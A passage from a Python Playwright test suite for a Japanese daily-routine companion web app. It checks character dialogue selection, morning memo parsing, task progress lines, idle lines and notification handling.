        self.assertEqual(len(page.evaluate("window.__ripples")), 1)
        page.clock.run_for(1200)
        self.assertEqual(page.eval_on_selector_all(".touch-ripple", "els => els.length"), 0)
        page.emulate_media(reduced_motion="reduce")
        page.mouse.click(*box)
        self.assertEqual(len(page.evaluate("window.__ripples")), 1)
        self.assertEqual(self.bubble(page), "昼のタッチ")  # 反応はする

    def test_touch_by_tapping_emblem_but_not_parts_or_during_evening_offer(self):
        """紋章を押すと反応する。セリフの面・記録のボタンの上、夕方の提案中は反応しない"""
        page = self.scene_page(10, 0)
        box = page.eval_on_selector("#portrait", "e => { const r = e.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; }")
        before = self.bubble(page)
        page.mouse.click(*box)
        self.assertEqual(self.bubble(page), "昼のタッチ")
        page.evaluate("document.getElementById('bubble-text').textContent = 'そのまま'")
        page.click("#bubble-text")
        page.click("#records-more")
        page.click("#records-sheet-close")
        self.assertEqual(self.bubble(page), "そのまま")
        page.evaluate("document.getElementById('bubble-choices').hidden = false")
        page.mouse.click(*box)
        self.assertEqual(self.bubble(page), "そのまま")
        page.evaluate("document.getElementById('bubble-choices').hidden = true")
        page.mouse.move(*box)
        page.mouse.down()
        page.clock.run_for(800)
        page.mouse.up()
        self.assertEqual(self.bubble(page), "昼のタッチ")  # 場所のない長押しは通常のタッチ
        self.assertNotEqual(before, None)

    def test_scene_first_launch_only_for_new_users(self):
        """初回起動（D-083 ③）：記録・日報・タスクがないときだけ、ホームで1回。前から使っている人には出さない"""
        page = self.scene_page(10, 0)
        self.assertEqual(self.bubble(page), "初回")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(200)
        self.assertNotEqual(self.bubble(page), "初回")
        page = self.scene_page(10, 0, init=MOOD_NORMAL)
        self.assertNotEqual(self.bubble(page), "初回")

    def test_scene_care_lines_once_a_day_and_priority(self):
        """翌日の再訪（疲れた次の日・就寝が遅かった次の日）・疲れた日は1日1回。節目より先。2回目に開くと次の候補（D-083 ④）"""
        reports = {"2026-11-08": {"mood": "tired", "savedAt": 1}}
        records = {"2026-11-03": {"wake": {"time": "07:00", "at": 1}}, "2026-11-08": {"sleep": {"time": "01:30", "at": 2}}}
        init = "localStorage.setItem('db.reports', %s); localStorage.setItem('db.records', %s);" % (json.dumps(json.dumps(reports)), json.dumps(json.dumps(records)))
        page = self.scene_page(8, 0, init=init)  # 11/3 から使って 11/9 は7日目
        self.assertEqual(self.bubble(page), "疲れた翌日")
        opens = []
        for _ in range(3):
            page.reload()
            page.wait_for_function("dialogue !== null")
            page.wait_for_timeout(150)
            opens.append(self.bubble(page))
        self.assertEqual(opens[:2], ["遅寝の翌日", "7日目"])
        self.assertNotIn(opens[2], ["疲れた翌日", "遅寝の翌日", "7日目"])  # どれも出したので、ふだんの一言
        tired = "localStorage.setItem('db.reports', JSON.stringify({ '2026-11-09': { mood: 'tired', savedAt: 1 } }));"
        page = self.scene_page(13, 0, init=tired)
        self.assertEqual(self.bubble(page), "疲れた日")

    def test_scene_tasks_none_done_once_a_day(self):
        """まだ0件（D-199）：今日までのタスクがあり1件も終わっていなければ、ホームを開いたとき1日1回。夜・深夜・期限が先だけ・1件終わった日は言わない"""
        task = lambda i, due, done="null": '{ id: "%s", title: "T", due: "%s", done: %s !== null, doneAt: %s, createdAt: 1 }' % (i, due, done, done)
        put = lambda *ts: "localStorage.setItem('db.tasks', JSON.stringify([%s]));localStorage.setItem('db.scenes', JSON.stringify({ first: '2026-11-08', since: '2026-11-08', shown: {} }));" % ",".join(ts)
        reopen = """() => { Math.random = () => 0.9; const c = dialogue.home.conditions; if (!c.some((x) => x.id === 'tasks_none_done')) c.push({ id: 'tasks_none_done', lines: ['まだ{left}件'] });
          applyOpenParams(new URLSearchParams()); return document.getElementById('bubble-text').textContent; }"""
        two = put(task("a", "2026-11-09"), task("b", "2026-11-08"), task("c", "2026-11-20"))
        page = self.scene_page(10, 0, init=two)
        self.assertEqual(page.evaluate(reopen), "まだ2件")
        self.assertNotIn("まだ", page.evaluate(reopen))  # 同じ日は1回だけ
        for hour, day, init in [(20, 9, two), (2, 10, two), (10, 9, put(task("c", "2026-11-20"))),
                                (10, 9, put(task("a", "2026-11-09"), task("d", "2026-11-09", str(self.at_ms(9, 9, 30)))))]:
            with self.subTest(hour=hour, init=init):
                self.assertNotIn("まだ", self.scene_page(hour, 0, init=init, day=day).evaluate(reopen))

    def test_scene_tasks_progress_when_back_home(self):
        """タスクを完了してホームに戻ると、今日の進み具合（残りあり／今日までの分が全部）。増えていなければ出さない"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1},
                 {"id": "b", "title": "請求書", "due": "2026-11-09", "done": False, "createdAt": 2}]
        init = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + MOOD_NORMAL
        page = self.scene_page(11, 0, init=init)
        first = self.bubble(page)
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list .task-item[data-id=a] .task-done-btn")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "1つ片づいた。残り1")
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "1つ片づいた。残り1")  # 増えていなければ変えない
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list .task-item[data-id=b] .task-done-btn")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "全部片づいた")
        self.assertNotEqual(first, None)

    MEMO_REPORT = staticmethod(lambda memo, day="2026-11-08": "localStorage.setItem('db.reports', %s);" % json.dumps(json.dumps({day: {"mood": "normal", "memo": memo, "savedAt": 1}})))

    def test_morning_memo_reading(self):
        """明日へのメモの読み方（D-161・Q4 A）：1行1件、時刻のある行のうち一番早いもの。項目名は16文字まで。時刻がなければ最初の行"""
        page = self.scene_page(11, 0)
        cases = [
            ("・買い物\n10時半から歯医者\n午後3時 打ち合わせ", "今日は10時半から歯医者の予定があるな。他にも2件ある。"),
            ("10:00 会議の予定。", "今日は10時から会議の予定があるな。"),
            ("１５：００　面談\n9時15分〜朝礼", "今日は9時15分から朝礼の予定があるな。他にも1件ある。"),
            ("3時間作業\n資料を作る", "昨日のメモに『3時間作業』とある。他にも1件ある。"),  # 「3時間」は時刻ではない
            ("14時から とても長い名前の打ち合わせを本社の会議室で", "今日は14時からとても長い名前の打ち合わせを本社…の予定があるな。"),
            ("10時、歯医者。午後2時から会議／買い物", "今日は10時から歯医者の予定があるな。他にも2件ある。"),  # 1行の欄なので「、」「。」「／」でも分ける
            ("", ""),
        ]
        for memo, want in cases:
            got = page.evaluate("""(m) => { localStorage.setItem('db.reports', JSON.stringify({ '2026-11-08': { memo: m, savedAt: 1 } }));
                                          return Scenes.memoText(new Date(2026, 10, 9, 7, 0)); }""", memo)
            self.assertEqual(got, want, memo)

    def test_morning_memo_on_home_once(self):
        """明日へのメモ（D-161・Q5 A）：朝4〜10時に、その日はじめてホームを開いたとき1回だけ。10時を過ぎたら出さない。前の日の日報だけ"""
        init = self.MEMO_REPORT("10時から歯医者")
        page = self.scene_page(7, 0, init=init)
        self.assertEqual(self.bubble(page), "今日は10時から歯医者の予定があるな。")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.scenes')"))["shown"]["memo"], "2026-11-09")
        page.reload()  # 開き直しても、その日はもう出さない
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'")
        self.assertNotIn("歯医者", self.bubble(page))
        page = self.scene_page(10, 30, init=init)  # 10時を過ぎたら出さない
        self.assertNotIn("歯医者", self.bubble(page))
        page = self.scene_page(7, 0, init=self.MEMO_REPORT("10時から歯医者", day="2026-11-07"))  # おとといの日報は読まない
        self.assertNotIn("歯医者", self.bubble(page))

    def test_morning_memo_added_to_wake(self):
        """ホームで出す前に「起きた」を押したら、起きたの返事に添える（1回だけ。今日の予定がない日。ある日は D-224）"""
        page = self.scene_page(7, 0, init=self.MEMO_REPORT("10時から歯医者"))
        page.evaluate("localStorage.setItem('db.scenes', JSON.stringify({ ...JSON.parse(localStorage.getItem('db.scenes')), shown: {} }))")  # まだ出していないことにする
        page.click(".act[data-record=wake]")
        self.assertTrue(self.bubble(page).endswith("今日は10時から歯医者の予定があるな。"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.scenes')"))["shown"]["memo"], "2026-11-09")
        self.assertEqual(page.evaluate("Scenes.memoForRecord(new Date(2026, 10, 9, 7, 30))"), "")

    def test_morning_memo_particles(self):
        """時刻のすぐ後ろの言葉（D-224）：「に」「の」などは項目名に入れない。「までに」「ごろに」「前に」は時刻の一部として読む"""
        page = self.scene_page(11, 0)
        page.evaluate("dialogue.morning_memo.conditions.find((c) => c.id === 'timed').lines = ['{time}に『{item}』']")
        cases = [
            ("10時に布団を干す", "10時に『布団を干す』"), ("10時 布団を干す", "10時に『布団を干す』"), ("10:00に歯医者", "10時に『歯医者』"),
            ("９時半に、電話", "9時半に『電話』"), ("18時には帰る", "18時に『帰る』"), ("10時の歯医者", "10時に『歯医者』"), ("10時は歯医者", "10時に『歯医者』"),
            ("10時からは会議", "10時に『会議』"), ("10時より会議", "10時に『会議』"), ("10時で予約", "10時に『予約』"),
            ("10時までに市役所", "10時までに『市役所』"), ("午後3時15分までに書類を出す", "15時15分までに『書類を出す』"),
            ("10時ごろに洗濯", "10時ごろに『洗濯』"), ("10時頃洗濯", "10時頃に『洗濯』"), ("10時ごろ、洗濯", "10時ごろに『洗濯』"),
            ("10時過ぎに家を出る", "10時過ぎに『家を出る』"), ("10時前に家を出る", "10時前に『家を出る』"),
            ("10時まで会議", "昨日のメモに『10時まで会議』とある。"), ("市役所は10時まで", "昨日のメモに『市役所は10時まで』とある。"),  # いつまで続くか。その時刻の予定ではない
            ("10時にんじんを買う", "10時に『にんじんを買う』"), ("10時ににんじんを買う", "10時に『にんじんを買う』"),  # 項目名の頭は外さない
            ("10時はいしゃ", "10時に『はいしゃ』"), ("10時前田さんと面談", "10時に『前田さんと面談』"), ("10時からから揚げを仕込む", "10時に『から揚げを仕込む』"),
            ("歯医者は10時", "10時に『歯医者』"), ("歯医者10時から", "10時に『歯医者』"),
        ]
        got = page.evaluate("""(list) => list.map((m) => { localStorage.setItem('db.reports', JSON.stringify({ '2026-11-08': { memo: m, savedAt: 1 } }));
                                       return Scenes.memoText(new Date(2026, 10, 9, 7, 0)); })""", [m for m, _ in cases])
        self.assertEqual(dict(zip([m for m, _ in cases], got)), dict(cases))

    EVENT_TODAY = "localStorage.setItem('db.events', %s);" % json.dumps(json.dumps([{"id": "e1", "title": "買い出し", "date": "2026-11-09", "endDate": "2026-11-09", "allDay": False, "start": "15:00", "end": "16:00", "place": "", "note": "", "createdAt": 1, "updatedAt": 1}]))
    MEMO_LINE = "今日は10時から歯医者の予定があるな。"

    def wake_from_notification(self, minute=0):
        """「起きた」の声掛けの通知を押して開く（その場で記録する。D-099）"""
        return self.scene_page(7, minute, init=self.MEMO_REPORT("10時から歯医者") + self.EVENT_TODAY
                               + "if (!sessionStorage.opened) { sessionStorage.opened = 1; history.replaceState(null, '', '?source=webpush&record=wake&day=2026-11-09'); }")

    def test_wake_reply_leaves_memo_for_next_time(self):
        """今日の予定がある日は、起きたの返事に予定だけを添え、明日へのメモは続けない（D-224）。メモは次の記録の返事か、ホームに戻ったときに1回だけ"""
        shown = lambda page: (json.loads(page.evaluate("localStorage.getItem('db.scenes')") or "{}").get("shown") or {}).get("memo")
        page = self.wake_from_notification()
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'")
        self.assertIn("買い出し", self.bubble(page))
        self.assertNotIn("歯医者", self.bubble(page))
        self.assertIsNone(shown(page))
        page.evaluate("recordNow('breakfast')")  # 次の記録の返事に添える
        self.assertTrue(self.bubble(page).endswith(self.MEMO_LINE), self.bubble(page))
        self.assertEqual(shown(page), "2026-11-09")
        page.evaluate("recordNow('brush')")
        self.assertNotIn("歯医者", self.bubble(page))
        page = self.wake_from_notification()  # ほかの画面からホームに戻ったとき
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'")
        for want in (True, False):
            page.evaluate("location.hash = '#tasks'")
            page.wait_for_function("!document.getElementById('view-tasks').hidden")
            page.evaluate("location.hash = '#home'")
            page.wait_for_function("!document.getElementById('view-home').hidden")
            if want:
                self.assertEqual(self.bubble(page), self.MEMO_LINE)
                page.evaluate("recordNow('breakfast')")
            else:
                self.assertNotIn("歯医者", self.bubble(page))
        page = self.scene_page(7, 0, init=self.MEMO_REPORT("10時から歯医者") + self.EVENT_TODAY)  # 起きたを押していなければ、ほかの記録の返事には添えない
        page.evaluate("localStorage.setItem('db.scenes', JSON.stringify({ ...JSON.parse(localStorage.getItem('db.scenes')), shown: {} }))")
        page.evaluate("recordNow('breakfast')")
        self.assertNotIn("歯医者", self.bubble(page))

    def test_home_line_weights(self):
        """一言の重さ（D-161）：自動の一言は、今の一言より重いか同じときだけ入れ替える。押した操作の返事はいつでも。開き直したら数え直す。
        明日へのメモ（重さ1）は、戻ったときのタスクの進み具合（重さ2）で消さない"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1},
                 {"id": "b", "title": "請求書", "due": "2026-11-09", "done": False, "createdAt": 2}]
        init = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + self.MEMO_REPORT("10時から歯医者")
        page = self.scene_page(7, 0, init=init)
        self.assertEqual(self.bubble(page), "今日は10時から歯医者の予定があるな。")
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list .task-item[data-id=a] .task-done-btn")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "今日は10時から歯医者の予定があるな。")  # 軽いもので上書きしない
        r = page.evaluate("""() => [
            showLine('home.tasks_all', { weight: LINE_WEIGHT.carry }),   // 3 は 1 を上書きしない
            showLine('home.tasks_all', { weight: LINE_WEIGHT.notice }),  // 同じ重さは入れ替える
            showLine('home.tasks_all'),                                  // 押した操作の返事はいつでも（あとは 2 として覚える）
            showLine('home.tasks_all', { weight: LINE_WEIGHT.idle }),    // 4 は 2 を上書きしない
            showLine('home.tasks_all', { weight: LINE_WEIGHT.after }),
            (resetHomeLine(), showLine('home.tasks_all', { weight: LINE_WEIGHT.normal })),  // 開き直したら何でも
        ]""")
        self.assertEqual(r, [False, True, True, False, True, True])

    def test_record_reaction_by_gap_and_again(self):
        """記録の返事（D-162・Q9 A）：食事・入浴は予定との差で分ける（1時間以上早い・遅い・それ以外）。
        同じ項目を10分以内にもう一度記録したら短い確認。押した直後の返事はいつでも出す"""
        page = self.clock_page(21, 0, init_script=MOOD_NORMAL)  # 入浴の予定 22:30 → 1時間半早い
        page.evaluate("recordNow('bath')")
        self.assertIn(page.text_content("#bubble-text"), ["今日は早めに済ませたんだな。"])
        page.evaluate("recordNow('bath')")  # 10分以内にもう一度
        self.assertIn(page.text_content("#bubble-text"), ["記録した。", "確かに付けた。"])
        page = self.clock_page(14, 0, init_script=MOOD_NORMAL)  # 昼食の予定 12:00 → 2時間遅い
        page.evaluate("recordNow('lunch')")
        self.assertEqual(page.text_content("#bubble-text"), "昼は食べられたようだな。")
        page = self.clock_page(12, 20, init_script=MOOD_NORMAL)  # 20分だけ遅い → 今までの文
        normal = page.evaluate("dialogue.record_done.conditions.find((c) => c.id === 'lunch').lines")
        page.evaluate("recordNow('lunch')")
        self.assertIn(page.text_content("#bubble-text"), normal)
        self.assertEqual(page.evaluate("recordTrigger('brush', new Date(2026, 10, 9, 20, 0))"), "record_done.brush")  # 歯磨きは分けない

    def test_after_report_line_when_back_home(self):
        """日報を保存してホームに戻ったら1回だけ「今日のことは把握した」（重さ2）"""
        page = self.scene_page(21, 0, init=MOOD_NORMAL)
        page.evaluate("location.hash = '#report'")
        page.fill("#report-log", "資料をまとめた")
        page.click("#report-save")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "把握した")
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "把握した")  # 2回目は出さない（変えない）
        self.assertEqual(page.evaluate("Scenes.backHome()"), False)

    def test_scene_carry_over_from_yesterday(self):
        """前日の引き継ぎ（D-162・Q11 A）：前日が期限のタスクが残っている・「楽しみ」と今日の予定・昨日の時刻のある予定。
        1日1回で、同じ場面は2日続けて出さない。「知っておいてほしいこと」に書いた分では出さない（週報だけで読む。D-240）"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-08", "done": False, "createdAt": 1}]
        reports = {"2026-11-08": {"mood": "normal", "know": "締め切りが不安", "log": "明日の映画が楽しみ", "savedAt": 1}}
        events = [{"id": "e1", "title": "歯医者", "allDay": False, "date": "2026-11-08", "start": "10:00", "end": "11:00"},
                  {"id": "e2", "title": "映画", "allDay": False, "date": "2026-11-09", "start": "18:00", "end": "20:00"}]
        init = ("localStorage.setItem('db.tasks', %s); localStorage.setItem('db.reports', %s); localStorage.setItem('db.events', %s);"
                % (json.dumps(json.dumps(tasks)), json.dumps(json.dumps(reports)), json.dumps(json.dumps(events))))
        page = self.scene_page(8, 0, init=init)
        opens = [self.bubble(page)]
        for _ in range(4):
            page.reload()
            page.wait_for_function("dialogue !== null")
            page.wait_for_timeout(150)
            opens.append(self.bubble(page))
        self.assertEqual(opens[:3], ["昨日のタスク1件", "楽しみの予定", "昨日の「歯医者」"])
        self.assertNotIn(opens[3], opens[:3])
        self.assertNotIn("気にしていたこと", opens)
        self.assertNotIn("締め切り", "".join(opens))  # 中身は読み上げない
        # 次の日：同じ場面は2日続けて出さない（前の日に出したものは飛ばす）
        shown = json.loads(page.evaluate("localStorage.getItem('db.scenes')"))["shown"]
        self.assertEqual(shown["home.after_looking_forward"], "2026-11-09")
        reports2 = {"2026-11-09": {"mood": "normal", "log": "明日も楽しみ", "savedAt": 1}}
        init2 = ("localStorage.setItem('db.reports', %s); localStorage.setItem('db.events', %s); localStorage.setItem('db.scenes', %s);"
                 % (json.dumps(json.dumps(reports2)), json.dumps(json.dumps([dict(events[1], date="2026-11-10")])), json.dumps(json.dumps({"first": "2026-11-01", "since": "2026-11-01", "shown": shown}))))
        page = self.scene_page(8, 0, init=init2, day=10)
        self.assertNotEqual(self.bubble(page), "楽しみの予定")

    def test_scene_reads_longest_event_of_yesterday(self):
        """昨日の予定の名前を読む（D-214）：時刻のある予定のうち、いちばん長いもの1つ。同じ長さなら早く始まるほう。
        7日たつまでに読んだ名前は飛ばして次に長いもの（ちょうど7日後は読む）。全部飛ばす日は出さない。2日続けては出さない"""
        ev = lambda title, start, end, date="2026-11-08": {"id": title + start, "title": title, "allDay": False, "date": date, "start": start, "end": end}
        allday = {"id": "trip", "title": "旅行", "allDay": True, "date": "2026-11-07", "endDate": "2026-11-08", "start": None, "end": None}
        def opened(events, read=None, shown=None):
            scenes = {"first": "2026-10-01", "since": "2026-10-01", "shown": shown or {}}
            if read: scenes["eventRead"] = read
            init = "".join("if (!localStorage.getItem('%s')) localStorage.setItem('%s', %s);" % (k, k, json.dumps(json.dumps(v))) for k, v in (("db.events", events), ("db.scenes", scenes)))
            page = self.scene_page(8, 0, init="Math.random = () => 0.9;" + init)
            return page, self.bubble(page), json.loads(page.evaluate("localStorage.getItem('db.scenes')")).get("eventRead")
        three = [allday, ev("朝会", "09:00", "09:15"), ev("研修", "13:00", "17:00"), ev("歯医者", "18:00", "19:00")]
        page, line, read = opened(three)
        self.assertEqual([line, read], ["昨日の「研修」", {"研修": "2026-11-09"}])  # 終日の旅行は読まない
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(150)
        self.assertNotIn("昨日の「", self.bubble(page))  # 1日1回
        self.assertEqual(opened([ev("午後の会議", "15:00", "16:00"), ev("午前の会議", "10:00", "11:00")])[1], "昨日の「午前の会議」")  # 同じ長さ
        self.assertEqual(opened(three, {"研修": "2026-11-03"})[1:], ("昨日の「歯医者」", {"研修": "2026-11-03", "歯医者": "2026-11-09"}))  # 6日前に読んだ → 次に長いもの
        self.assertEqual(opened(three, {"研修": "2026-11-02"})[1:], ("昨日の「研修」", {"研修": "2026-11-09"}))  # ちょうど7日後は読む
        page, line, read = opened(three, {"研修": "2026-11-05", "歯医者": "2026-11-05", "朝会": "2026-11-06"})
        self.assertNotIn("昨日の「", line)  # 全部飛ばす日は出さない
        self.assertNotIn("昨日の「", opened(three, None, {"home.after_event": "2026-11-08"})[1])  # 2日続けて出さない
        self.assertEqual(opened([ev("夜行バス", "22:00", "09:00"), ev("夕食会", "18:00", "20:00")])[1], "昨日の「夕食会」")  # まだ終わっていないものは読まない
        self.assertNotIn("昨日の「", opened([allday])[1])
        # 本物のセリフ：どの話し方の文にも {title} があり、名前が入る
        for line in self.real_lines("home", "after_event"):
            self.assertIn("「{title}」", line)

    def test_idle_line_once_per_stay(self):
        """放置セリフ（D-162・Q10 A）：ホームで60秒触らなければ1回だけ。触ると数え直す。ほかの画面に移って戻ったら新しい滞在。
        重い一言（記録の返事など）は入れ替えない"""
        page = self.clock_page(14, 0, init_script=MOOD_NORMAL)
        idle = page.evaluate("dialogue.home_idle.conditions[0].lines")
        page.evaluate("resetHomeLine(); showLine('idle_greeting.day', { weight: LINE_WEIGHT.normal }); IdleLine.startStay()")
        page.clock.run_for(40_000)
        page.mouse.click(5, 300)  # 触ったら数え直す
        page.clock.run_for(40_000)
        self.assertNotIn(page.text_content("#bubble-text"), idle)
        page.clock.run_for(25_000)
        self.assertIn(page.text_content("#bubble-text"), idle)
        page.evaluate("resetHomeLine(); showLine('idle_greeting.day', { weight: LINE_WEIGHT.normal })")
        page.clock.run_for(120_000)  # 同じ滞在では2回目を出さない
        self.assertNotIn(page.text_content("#bubble-text"), idle)
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        page.evaluate("resetHomeLine(); showLine('idle_greeting.day', { weight: LINE_WEIGHT.normal })")
        page.clock.run_for(61_000)  # 戻ったら新しい滞在
        self.assertIn(page.text_content("#bubble-text"), idle)
        # 記録の返事（重さ2）は放置セリフ（4）で入れ替えない
        page.evaluate("location.hash = '#tasks'"); page.evaluate("location.hash = '#home'")
        page.evaluate("recordNow('brush')")
        reply = page.text_content("#bubble-text")
        page.clock.run_for(120_000)
        self.assertEqual(page.text_content("#bubble-text"), reply)

    def test_scene_rare_once_a_day(self):
        """レア：開いたときに低い確率で、1日1回まで"""
        init = MOOD_NORMAL + "localStorage.setItem('db.tasks', '[]'); Math.random = () => 0;"
        page = self.scene_page(11, 0, init=init + "localStorage.setItem('db.records', JSON.stringify({ '2026-11-08': { wake: { time: '07:00', at: 1 } } }));")
        self.assertEqual(self.bubble(page), "レア")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(150)
        self.assertNotEqual(self.bubble(page), "レア")

    def test_real_lines_by_tone_and_ahau_bubble(self):
        """本物のセリフ集（D-085）：話し方ごとの文が出る。アハウの合いの手はホームの小さな吹き出しに分け、次のセリフ・ほかの画面で消える。通知はキィニチの文だけ"""
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": 375, "height": 667})
        self.addCleanup(ctx.close)
        ctx.add_init_script(READY)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        page.goto(self.base + "real/index.html?mode=standalone")
        page.wait_for_function("dialogue !== null && dialogue.touch")
        real = json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))
        cond = lambda t, i: next(c for c in real[t]["conditions"] if c["id"] == i)
        self.assertEqual(page.evaluate("candidates('record_done.breakfast')"), cond("record_done", "breakfast")["lines"])
        page.evaluate("Prefs.set('tone', 'sweet')")
        self.assertEqual(page.evaluate("candidates('record_done.breakfast')"), cond("record_done", "breakfast")["lines_sweet"])
        page.evaluate("Prefs.set('tone', 'client')")
        rapid = cond("touch", "rapid")["lines"][2]
        kinich, ahau = [x.strip() for x in rapid.split("／ アハウ：")]
        page.evaluate("showLine('touch.rapid', { index: 2 })")
        self.assertEqual(page.text_content("#bubble-text"), kinich)
        self.assertTrue(page.is_visible("#ahau-line"))
        self.assertEqual(page.text_content("#ahau-text"), ahau)
        box = page.eval_on_selector_all("#ahau-line, .dialogue", "els => els.map(e => e.getBoundingClientRect()).map(r => [r.left, r.right, r.bottom, r.top])")
        self.assertLessEqual(box[0][2], box[1][3] + 1)  # セリフの面に重ならない（上に出る）
        self.assertLessEqual(box[0][1], 375)
        page.evaluate("showLine('touch.day')")
        self.assertTrue(page.is_hidden("#ahau-line"))  # 合いの手のないセリフでは消える
        page.evaluate("showLine('touch.rapid', { index: 2 })")
        page.evaluate("location.hash = '#tasks'")
        self.assertTrue(page.is_hidden("#ahau-line"))  # ほかの画面へ移ったら消える
        self.assertEqual(page.evaluate("kinichOnly(%s)" % json.dumps(rapid)), kinich)  # 通知・ほかの画面はキィニチの文だけ
        bodies = page.evaluate("Object.values(Voice.plan(new Date())).map((v) => v.body)")
        self.assertFalse(any("アハウ" in b for b in bodies), bodies)

    def test_notification_finds_same_line_when_order_changed(self):
        """通知の URL の h（文の印）で、セリフ集の並びが変わっても通知と同じ文を出す。見つからなければ選び直す（D-081）"""
        lines = ["わかった。何かあったら声をかけてくれ。", "了解。進捗、気になったらこっちから聞く。"]
        page = self.clock_page(9, 3)
        h1 = page.evaluate("lineHash(%s)" % json.dumps(lines[1]))
        # 予約したときは2番目（line=1）だったが、並びが入れ替わって今は1番目（line=0）にあるつもり：line=0 と 2番目の印
        page = self.clock_page(9, 3, "&source=webpush&trigger=work_start.default&line=0&h=" + h1)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertEqual(page.text_content("#bubble-text"), lines[1])
        self.assertNotIn("h=", page.evaluate("location.search"))  # 使い終えたら URL から外す
        # 番号と印が合っていればそのまま
        page = self.clock_page(9, 3, "&source=webpush&trigger=work_start.default&line=1&h=" + h1)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertEqual(page.text_content("#bubble-text"), lines[1])
        # 文が変わって見つからないときは、番号に頼らず候補から選ぶ（違う文を「通知の文」として出さない）
        page = self.clock_page(9, 3, "&source=webpush&trigger=work_start.default&line=0&h=zzzz")
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertIn(page.text_content("#bubble-text"), lines)
        # 声掛けの予約の URL にも印が付く
        url = page.evaluate("Object.values(Voice.plan(new Date(2026, 10, 9, 9, 3)))[0].url")
        body = page.evaluate("Object.values(Voice.plan(new Date(2026, 10, 9, 9, 3)))[0].body").split("\n")[0]
        self.assertIn("&h=" + page.evaluate("lineHash(%s)" % json.dumps(body)), url)

    def primaries(self, page):
        return page.eval_on_selector_all(".act.primary", "els => els.map(e => e.dataset.record)")

    def test_only_one_primary_action(self):
        page = self.clock_page(7, 12)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertEqual(self.primaries(page), ["wake"])
        page = self.clock_page(11, 30)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertEqual(self.primaries(page), ["work_start"])
        page = self.clock_page(12, 41, "&source=webpush&trigger=midday_check.meal_overdue&line=0")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        self.assertEqual(self.primaries(page), ["work_start"])  # 通知から開いても記録ボタンは普段どおり（D-024）
        self.assertIsNone(page.query_selector("#play-voice"))

    ACCENT_SCAN = """(allowedBorder) => {
      const ACCENT = 'rgb(232, 196, 92)';
      const els = [...document.querySelectorAll('#view-home *, .tabbar, .tabbar *')]
        .filter((e) => e.getClientRects().length > 0);           // 表示されているものだけ
      const bg = els.filter((e) => getComputedStyle(e).backgroundColor === ACCENT);
      const borderOf = (e) => ['Top', 'Right', 'Bottom', 'Left'].some((k) => {
        const cs = getComputedStyle(e);
        return cs['border' + k + 'Style'] !== 'none' && parseFloat(cs['border' + k + 'Width']) > 0 && cs['border' + k + 'Color'] === ACCENT;
      });
      const tabActive = (e) => !!e.closest('.tabbar a[aria-current]');
      const colorBad = els.filter((e) => getComputedStyle(e).color === ACCENT && !e.closest('.nameplate') && !tabActive(e) && !bg.includes(e));
      const borderBad = els.filter((e) => borderOf(e) && !bg.includes(e) && !allowedBorder.some((sel) => e.matches(sel)));
      const name = (e) => e.id || e.className || e.tagName;
      return { bg: bg.map(name), colorBad: colorBad.map(name), borderBad: borderBad.map(name) };
    }"""

    def test_accent_usage_on_home(self):
        # 通常（7:12）：金の塗りは 1 つ、金の文字・枠は名前欄と選択中のタブだけ（V3-08）
        page = self.clock_page(7, 12)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        r = page.evaluate(self.ACCENT_SCAN, [".nameplate"])
        self.assertEqual(len(r["bg"]), 1, r)
        self.assertEqual(r["colorBad"], [], r)
        self.assertEqual(r["borderBad"], [], r)
        # 通知から開いた直後（12:41）：塗りは主ボタン（仕事開始）1つだけ（D-024）
        page = self.clock_page(12, 41, "&source=webpush&trigger=midday_check.meal_overdue&line=0")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        r = page.evaluate(self.ACCENT_SCAN, [".nameplate"])
        self.assertEqual(len(r["bg"]), 1, r)
        self.assertEqual(r["borderBad"], [], r)

    # ---------- 記録の完了表示・取り消し・当日分の保存（T09, D-019 Q7=保存する） ----------
    def test_record_shows_done_state_and_can_be_undone(self):
        page = self.clock_page(7, 12)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        before = page.text_content("#bubble-text")
